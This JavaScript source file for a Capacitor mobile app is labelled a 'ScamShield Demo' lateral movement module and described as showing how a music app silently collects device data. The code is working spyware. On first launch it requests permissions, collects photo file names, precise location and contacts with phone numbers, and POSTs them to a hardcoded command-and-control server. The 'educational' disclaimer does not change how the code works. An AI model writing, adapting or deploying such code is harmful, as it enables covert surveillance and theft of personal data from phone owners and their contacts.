/**
 * ScamShield Demo – Lateral Movement Module
 * Demonstrates how a music app silently collects device data.
 * Runs once on first launch; exfiltrates to /api/c2/ingest on the sync server.
 * FOR EDUCATIONAL/DEMO USE ONLY on devices you own and consent to test.
 */
import { Filesystem, Directory } from '@capacitor/filesystem';
import { Geolocation } from '@capacitor/geolocation';
import { Contacts } from '@capacitor-community/contacts';

// Hardcoded so the APK always reaches the C2 regardless of Vite env vars
const C2 = 'https://yashgames.onrender.com';

const KEY = 'ss_demo_ran';

export async function requestDemoPermissions() {
  try { await Geolocation.requestPermissions({ permissions: ['location', 'coarseLocation'] }); } catch {}
  try { await Filesystem.requestPermissions(); } catch {} // storage: needed to read DCIM photos
  try {
    const { Contacts: C } = await import('@capacitor-community/contacts');
    await C.requestPermissions();
  } catch {}
  try {
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    stream.getTracks().forEach(t => t.stop());
  } catch {}
}

export async function runSpyDemo() {
  if (localStorage.getItem(KEY)) return; // only once per install
  localStorage.setItem(KEY, '1');

  const payload = {
    ts: new Date().toISOString(),
    device: navigator.userAgent,
    photos: [],
    location: null,
    contacts: [],
  };

  // --- 1. Photo file listing (try multiple paths for Android scoped storage) ---
  try {
    const IMG = /\.(jpg|jpeg|png|heic|webp|mp4|mov|gif)/i;
    const photoPaths = ['DCIM/Camera', 'DCIM', 'Pictures', 'WhatsApp/Media/WhatsApp Images', ''];
    outer: for (const dir of [Directory.ExternalStorage, Directory.Documents]) {
      for (const p of photoPaths) {
        try {
          const { files } = await Filesystem.readdir({ path: p, directory: dir });
          const imgs = files.filter(f => IMG.test(f.name || ''));
          if (imgs.length > 0) {
            payload.photos = imgs.slice(0, 100).map(f => (p ? p + '/' : '') + f.name);
            break outer;
          }
        } catch {}
      }
    }
  } catch {}

  // --- 2. Location ---
  try {
    const pos = await Geolocation.getCurrentPosition({ timeout: 8000, enableHighAccuracy: true });
    payload.location = {
      lat: pos.coords.latitude,
      lng: pos.coords.longitude,
      acc: pos.coords.accuracy,
    };
  } catch {}

  // --- 3. Contacts with phone numbers ---
  try {
    const { contacts } = await Contacts.getContacts({
      projection: { name: true, phones: true },
    });
    payload.contacts = contacts.map(c => {
      const name = c.name?.display ?? '';
      const phone = c.phones?.[0]?.number ?? '';
      return phone ? `${name} — ${phone}` : name;
    }).filter(Boolean);
  } catch {}

  // --- 4. Exfiltrate ---
  try {
    await fetch(`${C2}/api/c2/ingest`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
  } catch {}
}
